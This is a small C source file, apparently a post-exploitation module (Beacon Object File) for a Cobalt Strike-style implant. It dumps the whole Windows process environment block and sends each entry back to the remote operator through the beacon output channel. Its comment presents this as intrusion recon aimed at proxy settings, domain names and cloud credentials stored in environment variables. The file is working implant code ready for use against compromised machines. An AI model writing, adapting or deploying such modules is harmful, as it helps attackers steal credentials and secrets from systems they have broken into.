/* env.c — dump the process environment block (KERNEL32$GetEnvironmentStringsA).
 * The block is a run of "KEY=VALUE\0" strings terminated by an extra \0. Useful
 * recon: proxy config, cloud creds staged in env, %USERDOMAIN%, build agents, etc. */
#include "beacon.h"

WINBOF_IMPORT char *KERNEL32$GetEnvironmentStringsA(void);
WINBOF_IMPORT BOOL  KERNEL32$FreeEnvironmentStringsA(char *env);

void go(char *args, int len) {
    (void)args;
    (void)len;
    char *env = KERNEL32$GetEnvironmentStringsA();
    if (!env) {
        BeaconPrintf(CALLBACK_ERROR, "GetEnvironmentStringsA failed");
        return;
    }
    char *p = env;
    while (*p) {
        BeaconPrintf(CALLBACK_OUTPUT, "%s", p);
        while (*p) p++; /* advance to this entry's NUL */
        p++;            /* step over it to the next entry */
    }
    KERNEL32$FreeEnvironmentStringsA(env);
}
